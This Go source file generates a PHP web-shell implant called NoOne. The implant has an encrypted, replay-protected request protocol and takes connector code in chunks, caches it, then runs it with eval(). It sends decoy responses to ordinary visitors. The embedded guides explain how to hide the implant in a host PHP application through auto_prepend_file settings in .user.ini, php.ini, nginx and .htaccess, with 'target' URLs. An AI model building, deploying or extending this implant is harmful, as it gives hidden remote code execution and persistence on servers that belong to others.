package hooks

import (
	"fmt"
	"strings"

	"noone/internal/comm/traffic"
)

func GeneratePHPWithTrafficProfile(pskHex, siteBaseIDHex string, prependMode bool, tp traffic.TrafficProfile) *BuildResult {
	return GeneratePHPWithConnTag(pskHex, siteBaseIDHex, "default", prependMode, tp)
}

func GeneratePHPWithConnTag(pskHex, siteBaseIDHex, connTag string, prependMode bool, tp traffic.TrafficProfile) *BuildResult {
	respPrefix, respSuffix := splitResponseTemplate(tp.Response)
	reqCT := canonicalMediaType(tp.Request.ContentType)
	var cfgEntries strings.Builder
	fmt.Fprintf(&cfgEntries, "'pk' => pack('H*', %s),\n'si' => pack('H*', %s),\n'conn_tag' => %s,\n'me' => %s,\n'mr' => %d,\n'st' => %d",
		QuotePHPString(pskHex), QuotePHPString(siteBaseIDHex), QuotePHPString(connTag), QuotePHPString(tp.Request.Method), tp.MaxEncodedRequestBytes(), tp.Response.StatusCode)
	if reqCT != "" {
		fmt.Fprintf(&cfgEntries, ",\n'ct' => %s", QuotePHPString(reqCT))
	}
	if len(tp.Request.Match) > 0 && !phpStaticHeaderRules(tp) {
		var rules strings.Builder
		rules.WriteString("array(")
		for index, rule := range tp.Request.Match {
			if index > 0 {
				rules.WriteString(", ")
			}
			fmt.Fprintf(&rules, "array(%s, %s, %s, %s)", QuotePHPString(strings.ToLower(strings.TrimSpace(rule.Location))), QuotePHPString(rule.Name), QuotePHPString(strings.ToLower(strings.TrimSpace(rule.Op))), QuotePHPString(rule.Value))
		}
		rules.WriteByte(')')
		fmt.Fprintf(&cfgEntries, ",\n'ma' => %s", rules.String())
	}
	if tp.Request.Carrier.Type == traffic.CarrierTemplate {
		fmt.Fprintf(&cfgEntries, ",\n'le' => %s, 'ri' => %s", QuotePHPString(tp.Request.Carrier.LeftAnchor), QuotePHPString(tp.Request.Carrier.RightAnchor))
	}
	if tp.Request.Carrier.Type != traffic.CarrierRawBody && tp.Request.Carrier.Type != traffic.CarrierTemplate &&
		!(tp.Request.Carrier.Type == traffic.CarrierHeader && phpInlineHeaderName(tp.Request.Carrier.FieldName)) {
		fmt.Fprintf(&cfgEntries, ",\n'fi' => %s", QuotePHPString(tp.Request.Carrier.FieldName))
	}
	if len(tp.Response.Headers) > 0 {
		var responseHeaders strings.Builder
		responseHeaders.WriteString("array(")
		for index, pair := range sortedHeaderPairs(tp.Response.Headers) {
			if index > 0 {
				responseHeaders.WriteString(", ")
			}
			fmt.Fprintf(&responseHeaders, "array(%s, %s)", QuotePHPString(pair[0]), QuotePHPString(pair[1]))
		}
		responseHeaders.WriteByte(')')
		fmt.Fprintf(&cfgEntries, ",\n'hd' => %s", responseHeaders.String())
	}
	if tp.Response.Carrier.Type == traffic.CarrierTemplate {
		fmt.Fprintf(&cfgEntries, ",\n'px' => %s, 'sx' => %s", QuotePHPString(respPrefix), QuotePHPString(respSuffix))
	}
	configuration := "<?php\ncall_user_func(function () {\n$cfg = array(\n" + cfgEntries.String() + "\n);\n"

	fbCT := ""
	if tp.Response.FallbackContentType != "" {
		fbCT = fmt.Sprintf("header('Content-Type: ' . %s);\n", QuotePHPString(tp.Response.FallbackContentType))
	}
	tail := fmt.Sprintf(`if (basename(__FILE__) === basename(isset($S['SCRIPT_FILENAME']) ? $S['SCRIPT_FILENAME'] : '')) {
    if (function_exists('http_response_code')) http_response_code(%d);
    else header('HTTP/1.1 %d', true, %d);
    %secho %s;
}
`, tp.Response.FallbackStatus, tp.Response.FallbackStatus, tp.Response.FallbackStatus, fbCT, QuotePHPString(tp.Response.FallbackBody))
	filename := "noone.php"
	profile := "standalone"
	deployGuide := `### PHP Standalone Deployment Guide
1. Deploy ` + "`noone.php`" + ` to your PHP web root.
2. Configure the endpoint URL (for example ` + "`http://target/noone.php`" + `) and connection contract in NoOne.`
	rollbackGuide := `### PHP Standalone Rollback Guide
1. Delete ` + "`noone.php`" + ` from the PHP web root.`
	if prependMode {
		tail = "// unmatched prepend request: fall through to host app\n"
		filename = "noone-prepend.php"
		profile = "prepend"
		deployGuide = `### PHP Auto-Prepend Deployment Guide
1. Save the generated file as ` + "`noone-prepend.php`" + ` (for example ` + "`/var/www/html/noone-prepend.php`" + `).
2. Register ` + "`auto_prepend_file`" + ` using one of the following methods:
   - Per-directory ` + "`.user.ini`" + ` (PHP-FPM / CGI / FastCGI):
` + "```ini" + `
auto_prepend_file=/var/www/html/noone-prepend.php
` + "```" + `
     Note: ` + "`.user.ini`" + ` changes are cached by PHP for ` + "`user_ini.cache_ttl`" + ` seconds (default 300s) before taking effect.
   - Global ` + "`php.ini`" + ` (requires PHP-FPM / web server reload):
` + "```ini" + `
auto_prepend_file = /var/www/html/noone-prepend.php
` + "```" + `
   - PHP CLI built-in server:
` + "```bash" + `
php -d auto_prepend_file=/var/www/html/noone-prepend.php -S 0.0.0.0:8080 -t /var/www/html
` + "```" + `
   - Nginx FastCGI (` + "`location ~ \\.php$`" + `):
` + "```nginx" + `
fastcgi_param PHP_VALUE "auto_prepend_file=/var/www/html/noone-prepend.php";
` + "```" + `
   - Apache ` + "`mod_php`" + ` via ` + "`.htaccess`" + ` (requires ` + "`AllowOverride Options`" + ` or ` + "`AllowOverride All`" + ` on the directory):
` + "```apache" + `
php_value auto_prepend_file "/var/www/html/noone-prepend.php"
` + "```" + `
3. Pair the site in NoOne using an existing host application ` + "`.php`" + ` endpoint URL (for example ` + "`http://target/index.php`" + `), rather than requesting ` + "`noone-prepend.php`" + ` directly.`
		rollbackGuide = `### PHP Auto-Prepend Rollback Guide
1. Remove the ` + "`auto_prepend_file`" + ` directive from ` + "`.user.ini`" + `, ` + "`php.ini`" + `, or ` + "`.htaccess`" + ` (wait for ` + "`user_ini.cache_ttl`" + ` or reload PHP-FPM / Apache).
2. Delete ` + "`noone-prepend.php`" + `.`
	}
	needReqChunk := !traffic.IsBodyCarrier(tp.Request.Carrier.Type)
	needRespPull := tp.Response.Carrier.Type == traffic.CarrierHeader || tp.Response.Carrier.Type == traffic.CarrierCookie
	content := compactPHPSource(configuration + phpBootstrapFor(needReqChunk, needRespPull) + phpHTTPAdapter(tp) + tail + "});\n")
	return &BuildResult{Runtime: "php", Profile: profile, Filename: filename, ContentType: "text/plain; charset=utf-8", Content: content, DeployGuide: deployGuide, RollbackGuide: rollbackGuide, SHA256: SHA256HexString(content)}
}

func boolLiteral(value bool) string {
	if value {
		return "true"
	}
	return "false"
}

func compactTemplateWhitespace(source string) string {
	var out strings.Builder
	for line := range strings.SplitSeq(source, "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		out.WriteString(line)
		out.WriteByte('\n')
	}
	return out.String()
}

const phpBootstrapBase = `
static $conn = null;
static $boot = null;
static $memStore = array();
$nn = array();
$nn['init'] = function (&$cfg) {
if (!empty($cfg['rd'])) return;
$cfg['pr'] = hash_hmac('sha256', $cfg['pk'], $cfg['si'], true);
foreach (array('magic' => 'magic', 'dc' => 'c2e/enc', 'vf' => 'c2e/mac', 'en' => 'e2c/enc', 'sg' => 'e2c/mac') as $k => $l) $cfg[$k] = hash_hmac('sha256', "nnep5/$l\x01", $cfg['pr'], true);
$cfg['magic'] = substr($cfg['magic'], 0, 2);
$cfg['tg'] = substr(hash_hmac('sha256', 'php-slot-v4:' . $cfg['conn_tag'] . ':' . __FILE__ . ':' . (string) @md5_file(__FILE__), $cfg['pr']), 0, 16);
$rr = getenv('RR_MODE');
$cfg['rs'] = extension_loaded('swoole') || extension_loaded('openswoole') || ($rr !== false && $rr !== '');
$cfg['mm'] = '';
$cfg['tp'] = '';
$cfg['dk'] = false;
if (!$cfg['rs']) {
if (function_exists('apcu_store') && (!function_exists('apcu_enabled') || apcu_enabled())) $cfg['mm'] = 'apcu';
elseif (function_exists('apc_store')) $cfg['mm'] = 'apc';
$base = rtrim(sys_get_temp_dir(), DIRECTORY_SEPARATOR);
$cfg['tp'] = $base !== '' ? $base . DIRECTORY_SEPARATOR . '.nn_' . $cfg['tg'] : '';
$cfg['dk'] = $base !== '' && @is_dir($base) && @is_writable($base) && (!@file_exists($cfg['tp']) || (!@is_link($cfg['tp']) && @is_dir($cfg['tp']) && @is_writable($cfg['tp'])));
}
$cfg['cp'] = (($cfg['rs'] || $cfg['mm'] !== '') ? 1 : ($cfg['dk'] ? 2 : 0)) | (function_exists('gzdecode') ? 4 : 0);
$cfg['rd'] = true;
};
$nn['rand'] = function ($len) {
    if (function_exists('random_bytes')) {
        try { $r = call_user_func('random_bytes', $len); if (is_string($r) && strlen($r) === $len) return $r; } catch (Throwable $e) {} catch (Exception $e) {}
    }
    $r = @file_get_contents('/dev/urandom', false, null, 0, $len);
    if (is_string($r) && strlen($r) === $len) return $r;
    if (function_exists('openssl_random_pseudo_bytes')) { $st = false; $r = openssl_random_pseudo_bytes($len, $st); if (is_string($r) && strlen($r) === $len && $st) return $r; }
    throw new RuntimeException('rng');
};
$nn['eq'] = function ($l, $r) {
    if (!is_string($l) || !is_string($r) || strlen($l) !== strlen($r)) return false;
    $d = 0; $n = strlen($l); for ($i = 0; $i < $n; $i++) $d |= ord($l[$i]) ^ ord($r[$i]);
    return $d === 0;
};
$nn['u32'] = function ($b, $o) { $v = unpack('N', substr($b, $o, 4)); return (float) sprintf('%u', $v[1]); };
$nn['add32'] = function ($l, $r) { $lo = ($l & 0xffff) + ($r & 0xffff); $hi = (($l >> 16) & 0xffff) + (($r >> 16) & 0xffff) + ($lo >> 16); return (($hi & 0xffff) << 16) | ($lo & 0xffff); };
$nn['rotl'] = function ($v, $n) { return (($v << $n) & 0xffffffff) | (($v >> (32 - $n)) & ((1 << $n) - 1)); };
$nn['qr'] = function (&$w, $a, $b, $c, $d) use (&$nn) {
    $add = $nn['add32']; $rot = $nn['rotl'];
    $w[$a] = $add($w[$a], $w[$b]); $w[$d] = $rot($w[$d] ^ $w[$a], 16);
    $w[$c] = $add($w[$c], $w[$d]); $w[$b] = $rot($w[$b] ^ $w[$c], 12);
    $w[$a] = $add($w[$a], $w[$b]); $w[$d] = $rot($w[$d] ^ $w[$a], 8);
    $w[$c] = $add($w[$c], $w[$d]); $w[$b] = $rot($w[$b] ^ $w[$c], 7);
};
$nn['chacha'] = function ($key, $ctr, $nonce, $src) use (&$nn) {
    $qr = $nn['qr']; $add = $nn['add32'];
    $st = array_merge(array(0x61707865, 0x3320646e, 0x79622d32, 0x6b206574), unpack('V8', $key), array(0), unpack('V3', $nonce));
    $out = '';
    $n = strlen($src);
    for ($off = 0; $off < $n; $off += 64) {
        $st[12] = $ctr++ & 0xffffffff; $w = $st;
        for ($r = 0; $r < 10; $r++) {
            $qr($w, 0, 4, 8, 12); $qr($w, 1, 5, 9, 13); $qr($w, 2, 6, 10, 14); $qr($w, 3, 7, 11, 15);
            $qr($w, 0, 5, 10, 15); $qr($w, 1, 6, 11, 12); $qr($w, 2, 7, 8, 13); $qr($w, 3, 4, 9, 14);
        }
        $blk = ''; for ($i = 0; $i < 16; $i++) $blk .= pack('V', $add($w[$i], $st[$i]));
        $part = substr($src, $off, 64); $out .= $part ^ substr($blk, 0, strlen($part));
    }
    return $out;
};
$nn['dir'] = function ($cfg) {
    if (!$cfg['dk']) return false;
    $d = $cfg['tp'];
    if (@is_link($d)) return false;
    if (!@is_dir($d)) { if (!@mkdir($d, 0700, true) && !@is_dir($d)) return false; @chmod($d, 0700); }
    return !@is_link($d) && @is_dir($d) && @is_writable($d);
};
$nn['lock'] = function ($cfg, $timeout) use (&$nn) {
    $dir = $nn['dir'];
    if (!$dir($cfg)) return false;
    $p = $cfg['tp'] . DIRECTORY_SEPARATOR . 'lock';
    if (@is_link($p)) return false;
    $fp = @fopen($p, 'c'); if (!is_resource($fp)) return false;
    @chmod($p, 0600); $dl = microtime(true) + $timeout;
    while (true) {
        if (@flock($fp, LOCK_EX | LOCK_NB)) return $fp;
        if (microtime(true) >= $dl) { @fclose($fp); return false; }
        usleep(5000);
    }
};
$nn['read'] = function (&$cfg, $slot, &$found) use (&$nn, &$memStore) {
    $found = false;
    $sl = $slot === 'source' || $slot === 'boot';
    if ($cfg['rs']) {
        if (!isset($memStore[$slot])) return null;
        $e = $memStore[$slot]; $now = time(); $limit = $e[2] > 0 ? $e[2] : ($sl ? 86400 : 0);
        if ($limit > 0 && $now - $e[1] > $limit) { unset($memStore[$slot]); return null; }
        $e[1] = $now; $memStore[$slot] = $e; $found = is_string($e[0]);
        return $found ? $e[0] : null;
    }
    if ($cfg['mm'] !== '') {
        $v = call_user_func_array($cfg['mm'] . '_fetch', array('nn:' . $cfg['tg'] . ':' . $slot, &$found));
        if (!$found || !is_string($v)) return null;
        if ($sl) call_user_func($cfg['mm'] . '_store', 'nn:' . $cfg['tg'] . ':' . $slot, $v, 3600);
        return $v;
    }
    if (!$cfg['dk']) return null;
    $p = $cfg['tp'] . DIRECTORY_SEPARATOR . $slot;
    if (!@is_file($p) || @is_link($p)) return null;
    if ($sl && @filemtime($p) < time() - 86400) { @unlink($p); return null; }
    $st = @file_get_contents($p);
    if (!is_string($st) || strlen($st) < 28) return null;
    $b = substr($st, 0, -16);
    $eq = $nn['eq']; $ch = $nn['chacha'];
    if (!$eq(substr(hash_hmac('sha256', $b, $cfg['sg'], true), 0, 16), substr($st, -16))) return null;
    if ($sl) @touch($p);
    $found = true;
    return $ch($cfg['en'], 1, substr($b, 0, 12), substr($b, 12));
};
$nn['write'] = function (&$cfg, $slot, $plain, $ttl) use (&$nn, &$memStore) {
    $sl = $slot === 'source' || $slot === 'boot';
    if ($cfg['rs']) { $memStore[$slot] = array($plain, time(), $ttl); return true; }
    if ($cfg['mm'] !== '') {
        if ($sl && $ttl <= 0) $ttl = 3600;
        return call_user_func($cfg['mm'] . '_store', 'nn:' . $cfg['tg'] . ':' . $slot, $plain, $ttl);
    }
    $dir = $nn['dir']; $rand = $nn['rand']; $ch = $nn['chacha'];
    if (!$dir($cfg)) return false;
    $n = $rand(12); $b = $n . $ch($cfg['en'], 1, $n, $plain);
    $st = $b . substr(hash_hmac('sha256', $b, $cfg['sg'], true), 0, 16);
    $tmp = @tempnam($cfg['tp'], '.nt'); if ($tmp === false) return false;
    @chmod($tmp, 0600); $dst = $cfg['tp'] . DIRECTORY_SEPARATOR . $slot;
    $ok = @file_put_contents($tmp, $st, LOCK_EX) === strlen($st);
    if ($ok) { $ok = @rename($tmp, $dst); if (!$ok && DIRECTORY_SEPARATOR === '\\') { @unlink($dst); $ok = @rename($tmp, $dst); } }
    if (!$ok) @unlink($tmp);
    return $ok;
};
$nn['del'] = function (&$cfg, $slot) use (&$nn, &$memStore) {
    if ($cfg['rs']) { unset($memStore[$slot]); return; }
    if ($cfg['mm'] !== '') call_user_func($cfg['mm'] . '_delete', 'nn:' . $cfg['tg'] . ':' . $slot);
    elseif ($cfg['dk']) @unlink($cfg['tp'] . DIRECTORY_SEPARATOR . $slot);
};
$nn['acceptNonce'] = function (&$cfg, $nonce) use (&$nn) {
    if (($cfg['cp'] & 3) === 0) return true;
    $lock = null;
    if (!$cfg['rs'] && $cfg['mm'] === '' && $cfg['dk']) { $lf = $nn['lock']; $lock = $lf($cfg, 2.0); if ($lock === false) return false; }
    $ok = false;
    try {
        $read = $nn['read']; $write = $nn['write'];
        $f = false; $enc = $read($cfg, 'replay', $f); $ring = $f ? json_decode($enc, true) : array();
        if (!is_array($ring)) $ring = array();
        $k = bin2hex($nonce); $now = time();
        foreach ($ring as $o => $ts) if (!is_int($ts) || $now - $ts > 240) unset($ring[$o]);
        $ok = !isset($ring[$k]);
        if ($ok) {
            if (count($ring) >= 256) { asort($ring, SORT_NUMERIC); $ks = array_keys($ring); unset($ring[$ks[0]]); }
            $ring[$k] = $now; $ok = $write($cfg, 'replay', json_encode($ring), 300);
        }
    } catch (Throwable $e) { $ok = false; } catch (Exception $e) { $ok = false; }
    if (is_resource($lock)) { @flock($lock, LOCK_UN); @fclose($lock); }
    return $ok;
};

$nn['openSuite'] = function ($s, $e, $m, $n, $a, $c, $t) use (&$nn) {
    $eq = $nn['eq']; $ch = $nn['chacha'];
    $r = defined('OPENSSL_RAW_DATA') ? OPENSSL_RAW_DATA : true;
    if ($s === 1) {
        if (PHP_VERSION_ID < 70100 || !function_exists('openssl_decrypt')) return null;
        $p = @openssl_decrypt($c, 'aes-128-gcm', substr($e, 0, 16), $r, $n, $t, $a);
        return $p === false ? null : $p;
    }
    if ($s !== 2 && $s !== 4) return null;
    if (!$eq(substr(hash_hmac('sha256', $a . $c, $m, true), 0, 16), $t)) return null;
    if ($s === 4) return $ch($e, 1, $n, $c);
    if (!function_exists('openssl_decrypt')) return null;
    if ($c === '') return '';
    $p = @openssl_decrypt($c, 'aes-128-ctr', substr($e, 0, 16), $r, $n . "\x00\x00\x00\x01");
    return $p === false ? null : $p;
};
$nn['aad'] = function ($dir, $s, $cl, $on) {
    return "\x50" . chr($dir) . chr($s) . pack('N', $cl) . $on;
};
$nn['pack'] = function ($cfg, $mode, $flags, $req, $plain) use (&$nn) {
    $rand = $nn['rand']; $ch = $nn['chacha']; $aadFn = $nn['aad'];
    $s = $req['su'];
    $on = $rand(12);
    $in = pack('N', time()) . $rand(8);
    $l = strlen($plain);
    $inner = $cfg['magic'] . chr(0x50 | $mode) . chr($flags | 1) . chr($s) . chr(($l >> 16) & 255) . chr(($l >> 8) & 255) . chr($l & 255) . $cfg['si'] . $req['wk'] . $in . $req['tr'] . $plain;
    $aad = $aadFn(1, $s, strlen($inner), $on);
    $r = defined('OPENSSL_RAW_DATA') ? OPENSSL_RAW_DATA : true;
    if ($s === 1) { $t = ''; $c = @openssl_encrypt($inner, 'aes-128-gcm', substr($cfg['en'], 0, 16), $r, $on, $t, $aad, 16); return $on . $c . $t; }
    $c = $s === 2 ? @openssl_encrypt($inner, 'aes-128-ctr', substr($cfg['en'], 0, 16), $r, $on . "\x00\x00\x00\x01") : $ch($cfg['en'], 1, $on, $inner);
    return $on . $c . substr(hash_hmac('sha256', $aad . $c, $cfg['sg'], true), 0, 16);
};
$nn['verify'] = function ($cfg, $w, $resp = false) use (&$nn) {
    $u32 = $nn['u32']; $open = $nn['openSuite']; $aadFn = $nn['aad'];
    $len = strlen($w);
    if ($len < 76 || $len > 1048652) return null;
    $on = substr($w, 0, 12); $cph = substr($w, 12, -16); $tg = substr($w, -16); $cl = strlen($cph);
    $ek = $resp ? $cfg['en'] : $cfg['dc']; $mk = $resp ? $cfg['sg'] : $cfg['vf'];
    $inner = null; $ms = 0;
    foreach (array(1, 2, 4) as $ts) {
        $inner = $open($ts, $ek, $mk, $on, $aadFn($resp ? 1 : 0, $ts, $cl, $on), $cph, $tg);
        if ($inner !== null) { $ms = $ts; break; }
    }
    if ($inner === null || strlen($inner) < 48 || substr($inner, 0, 2) !== $cfg['magic']) return null;
    $vm = ord($inner[2]); $fl = ord($inner[3]); $s = ord($inner[4]);
    $pl = (ord($inner[5]) << 16) | (ord($inner[6]) << 8) | ord($inner[7]);
    if (($vm >> 4) !== 5 || ($vm & 15) > 8 || $s !== $ms || (($fl & 1) !== 0) !== $resp || substr($inner, 8, 12) !== $cfg['si'] || $pl !== strlen($inner) - 48) return null;
    if (!$resp && abs(time() - $u32($inner, 24)) > 120) return null;
    return array('md' => $vm & 15, 'fl' => $fl, 'su' => $s, 'wk' => substr($inner, 20, 4), 'nc' => substr($inner, 24, 12), 'tr' => substr($inner, 36, 12), 'ln' => $pl, 'pl' => substr($inner, 48));
};
$nn['conn'] = function ($cfg, $src, $mode) {
    $cls = 'NN_C_' . substr(hash('sha256', $src), 0, 12);
    if (!class_exists($cls, false)) {
        $code = preg_replace('/\bclass\s+NoOneConnector\b/', 'class ' . $cls, $src, 1);
        if (!is_string($code) || strpos($code, 'class ' . $cls) === false) throw new RuntimeException('load');
        try { eval($code); } catch (Throwable $e) { throw new RuntimeException('load'); } catch (Exception $e) { throw new RuntimeException('load'); }
    }
    return new $cls($cfg['pk'], $cfg['si'], 0, null, $mode);
};
$nn['err'] = function ($cfg, $req, $code) use (&$nn) { $pack = $nn['pack']; return $pack($cfg, 0, 0x31, $req, "NNBS\x05\xff" . $code); };
$nn['unpack'] = function ($cfg, $d, $gz, $dig) use (&$nn) {
    $eq = $nn['eq'];
    if ($gz) { if (($cfg['cp'] & 4) === 0) return null; $d = @gzdecode($d, 262145); if (!is_string($d) || strlen($d) > 262144) return null; }
    return strlen($d) <= 262144 && $eq(hash('sha256', $d, true), $dig) ? $d : null;
};
$nn['stageChunk'] = function (&$cfg, $req, $p) use (&$nn, &$conn, &$boot) {
    $read = $nn['read']; $write = $nn['write']; $del = $nn['del']; $pack = $nn['pack']; $err = $nn['err'];
    $u32 = $nn['u32']; $unpack = $nn['unpack']; $connFn = $nn['conn']; $eq = $nn['eq'];
    if (($cfg['cp'] & 3) === 0 || strlen($p) < 56 || ord($p[7]) !== 0) return $err($cfg, $req, 'chunk_invalid');
    $f = false; $existing = $read($cfg, 'source', $f);
    if ($f && is_string($existing) && $eq(hash('sha256', $existing, true), substr($p, 24, 32))) return $pack($cfg, 0, 0x21, $req, "NNBS\x05\x01\x00\x00");
    $idx = ord($p[16]) * 256 + ord($p[17]); $tot = ord($p[18]) * 256 + ord($p[19]); $decl = (int) $u32($p, 20);
    if ($tot < 1 || $tot > 64 || $idx >= $tot || $decl > 262144 || strlen($p) === 56 || ($decl != strlen($p) - 56 && $tot === 1)) return $err($cfg, $req, 'chunk_invalid');
    $slot = 'transfer_' . bin2hex(substr($p, 8, 8));
    if ($idx === 0 && ($cfg['rs'] || $cfg['mm'] !== '')) {
        $af = false; $act = $read($cfg, 'active', $af);
        $act = $af && is_string($act) ? explode(',', $act) : array();
        if (count($act) >= 4 && !in_array($slot, $act, true)) return $err($cfg, $req, 'too_many_transfers');
        if (!in_array($slot, $act, true)) $act[] = $slot;
        $write($cfg, 'active', implode(',', $act), 90);
    } elseif ($idx === 0 && $cfg['dk']) {
        $act = glob($cfg['tp'] . DIRECTORY_SEPARATOR . 'transfer_*'); $live = 0;
        if (is_array($act)) foreach ($act as $fp) { if (@filemtime($fp) < time() - 60) @unlink($fp); else $live++; }
        if ($live >= 4) return $err($cfg, $req, 'too_many_transfers');
    }
    $f = false;
    $h = $idx === 0 ? pack('nnN', 0, $tot, $decl) . $p[6] . substr($p, 24, 32) : $read($cfg, $slot, $f);
    if (!is_string($h) || strlen($h) < 41 || ord($h[0]) * 256 + ord($h[1]) != $idx || ord($h[2]) * 256 + ord($h[3]) != $tot || $u32($h, 4) != $decl || $h[8] !== $p[6] || substr($h, 9, 32) !== substr($p, 24, 32)) { $del($cfg, $slot); return $err($cfg, $req, 'chunk_invalid'); }
    $d = ($idx === 0 ? '' : substr($h, 41)) . substr($p, 56);
    if (strlen($d) > $decl) { $del($cfg, $slot); return $err($cfg, $req, 'chunk_invalid'); }
    if ($idx + 1 < $tot) {
        if (!$write($cfg, $slot, pack('n', $idx + 1) . substr($h, 2, 39) . $d, 90)) return $err($cfg, $req, 'storage_failed');
        return $pack($cfg, 0, 0x21, $req, "NNBS\x05\x00" . pack('n', $idx + 1));
    }
    $del($cfg, $slot);
    if (strlen($d) != $decl) return $err($cfg, $req, 'chunk_invalid');
    $src = $unpack($cfg, $d, ord($h[8]) === 1, substr($h, 9, 32));
    if ($src === null) return $err($cfg, $req, 'digest_mismatch');
    $mode = $cfg['rs'] ? 'process_mem' : ($cfg['mm'] !== '' ? $cfg['mm'] : 'ephemeral');
    try {
        $c = $connFn($cfg, $src, $mode);
        if (!$write($cfg, 'source', $src, 0)) return $err($cfg, $req, 'storage_failed');
        $conn = $c;
        $rand = $nn['rand'];
        $boot = $rand(8);
        $write($cfg, 'boot', $boot, 0);
    } catch (Throwable $e) { return $err($cfg, $req, 'load_failed'); } catch (Exception $e) { return $err($cfg, $req, 'load_failed'); }
    return $pack($cfg, 0, 0x21, $req, "NNBS\x05\x01\x00\x00");
};
$nn['stageInline'] = function (&$cfg, $req, $p, $isBody) use (&$nn) {
    $err = $nn['err']; $u32 = $nn['u32']; $unpack = $nn['unpack']; $connFn = $nn['conn'];
    if (($cfg['cp'] & 3) !== 0 || !$isBody || strlen($p) < 60 || ord($p[7]) !== 0 || ord($p[16]) !== 0 || ord($p[17]) !== 0 || ord($p[18]) !== 0 || ord($p[19]) !== 1) return $err($cfg, $req, 'inline_unavailable');
    $len = (int) $u32($p, 56);
    if ($len > strlen($p) - 60 || $len > 262144 || (int) $u32($p, 20) != $len) return $err($cfg, $req, 'chunk_invalid');
    $src = $unpack($cfg, substr($p, 60, $len), ord($p[6]) === 1, substr($p, 24, 32));
    if ($src === null) return $err($cfg, $req, 'digest_mismatch');
    $in = substr($p, 60 + $len);
    if (strlen($in) < 76 || strlen($in) > 1048652) return $err($cfg, $req, 'chunk_invalid');
    try { $c = $connFn($cfg, $src, 'ephemeral'); return $c->handleInboundFrame($in, time()); } catch (Throwable $e) { return $err($cfg, $req, 'load_failed'); } catch (Exception $e) { return $err($cfg, $req, 'load_failed'); }
};
//@@NN_RESP_BEGIN
$nn['stashResp'] = function (&$cfg, $outWire) use (&$nn) {
    if (($cfg['cp'] & 3) === 0) return null;
    $verify = $nn['verify']; $meta = $verify($cfg, $outWire, true);
    if ($meta === null || ($meta['fl'] & 0x20) !== 0) return null;
    $rand = $nn['rand']; $write = $nn['write']; $pack = $nn['pack'];
    $id = $rand(8);
    if (!$write($cfg, 'resp_' . bin2hex($id), $outWire, 90)) return null;
    $slice = substr($outWire, 0, 1800);
    return $pack($cfg, 0, 0x20, $meta, "NNBS\x05\x04" . $id . pack('NN', strlen($outWire), 0) . $slice);
};
$nn['pullResp'] = function (&$cfg, $req, $p) use (&$nn) {
    $err = $nn['err']; $read = $nn['read']; $del = $nn['del']; $pack = $nn['pack']; $u32 = $nn['u32'];
    if (($cfg['cp'] & 3) === 0 || strlen($p) !== 18) return $err($cfg, $req, 'chunk_invalid');
    $slot = 'resp_' . bin2hex(substr($p, 6, 8));
    $off = (int) $u32($p, 14);
    $f = false; $data = $read($cfg, $slot, $f);
    if (!$f || !is_string($data) || $off < 0 || $off >= strlen($data)) return $err($cfg, $req, 'chunk_invalid');
    $slice = substr($data, $off, 1800);
    if ($off + strlen($slice) >= strlen($data)) $del($cfg, $slot);
    return $pack($cfg, 0, 0x20, $req, "NNBS\x05\x04" . substr($p, 6, 8) . pack('NN', strlen($data), $off) . $slice);
};
//@@NN_END
//@@NN_REQ_BEGIN
$nn['frameChunk'] = function (&$cfg, $req, $p, $conn) use (&$nn) {
    $err = $nn['err']; $read = $nn['read']; $write = $nn['write']; $del = $nn['del']; $pack = $nn['pack']; $u32 = $nn['u32']; $eq = $nn['eq'];
    if (($cfg['cp'] & 3) === 0 || strlen($p) <= 56 || ord($p[6]) !== 0 || ord($p[7]) !== 0) return $err($cfg, $req, 'chunk_invalid');
    $idx = ord($p[16]) * 256 + ord($p[17]); $tot = ord($p[18]) * 256 + ord($p[19]); $decl = (int) $u32($p, 20);
    if ($tot < 1 || $tot > 300 || $idx >= $tot || $decl < 76 || $decl > 524288 || ($decl !== strlen($p) - 56 && $tot === 1)) return $err($cfg, $req, 'chunk_invalid');
    $slot = 'ftransfer_' . bin2hex(substr($p, 8, 8));
    if ($idx === 0 && $cfg['dk'] && $cfg['mm'] === '' && !$cfg['rs']) {
        $act = glob($cfg['tp'] . DIRECTORY_SEPARATOR . 'ftransfer_*'); $live = 0;
        if (is_array($act)) foreach ($act as $fp) { if (@filemtime($fp) < time() - 60) @unlink($fp); else $live++; }
        if ($live >= 8) return $err($cfg, $req, 'too_many_transfers');
    }
    $f = false;
    $h = $idx === 0 ? pack('nnN', 0, $tot, $decl) . $p[6] . substr($p, 24, 32) : $read($cfg, $slot, $f);
    if (!is_string($h) || strlen($h) < 41 || ord($h[0]) * 256 + ord($h[1]) !== $idx || ord($h[2]) * 256 + ord($h[3]) !== $tot || (int) $u32($h, 4) !== $decl || $h[8] !== $p[6] || substr($h, 9, 32) !== substr($p, 24, 32)) { if ($idx === 0) $del($cfg, $slot); return $err($cfg, $req, 'chunk_invalid'); }
    $d = ($idx === 0 ? '' : substr($h, 41)) . substr($p, 56);
    if (strlen($d) > $decl) { $del($cfg, $slot); return $err($cfg, $req, 'chunk_invalid'); }
    if ($idx + 1 < $tot) {
        if (!$write($cfg, $slot, pack('n', $idx + 1) . substr($h, 2, 39) . $d, 90)) return $err($cfg, $req, 'storage_failed');
        return $pack($cfg, 0, 0x21, $req, "NNBS\x05\x00" . pack('n', $idx + 1));
    }
    $del($cfg, $slot);
    if (strlen($d) !== $decl) return $err($cfg, $req, 'chunk_invalid');
    if (!$eq(hash('sha256', $d, true), substr($h, 9, 32))) return $err($cfg, $req, 'digest_mismatch');
    $out = $conn->handleInboundFrame($d, time());
    return is_string($out) ? $out : $err($cfg, $req, 'exec_failed');
};
//@@NN_END
$nn['request'] = function (&$cfg, $w, $isBody) use (&$nn, &$conn, &$boot) {
    $verify = $nn['verify']; $read = $nn['read']; $write = $nn['write']; $del = $nn['del']; $pack = $nn['pack']; $err = $nn['err'];
    $connFn = $nn['conn']; $accept = $nn['acceptNonce']; $rand = $nn['rand'];
    if ($conn !== null) {
        $res = $conn->handleInboundFrame($w, time());
        if (is_string($res)) return $res;
    }
    $req = $verify($cfg, $w); if ($req === null) return null;
    if (($req['fl'] & 0x20) === 0) {
        if ($conn !== null) return null;
        $f = false; $src = $read($cfg, 'source', $f);
        if ($f && is_string($src)) {
            $m = $cfg['rs'] ? 'process_mem' : ($cfg['mm'] !== '' ? $cfg['mm'] : 'ephemeral');
            try { $conn = $connFn($cfg, $src, $m); return $conn->handleInboundFrame($w, time()); } catch (Throwable $e) { $del($cfg, 'source'); $conn = null; } catch (Exception $e) { $del($cfg, 'source'); $conn = null; }
        }
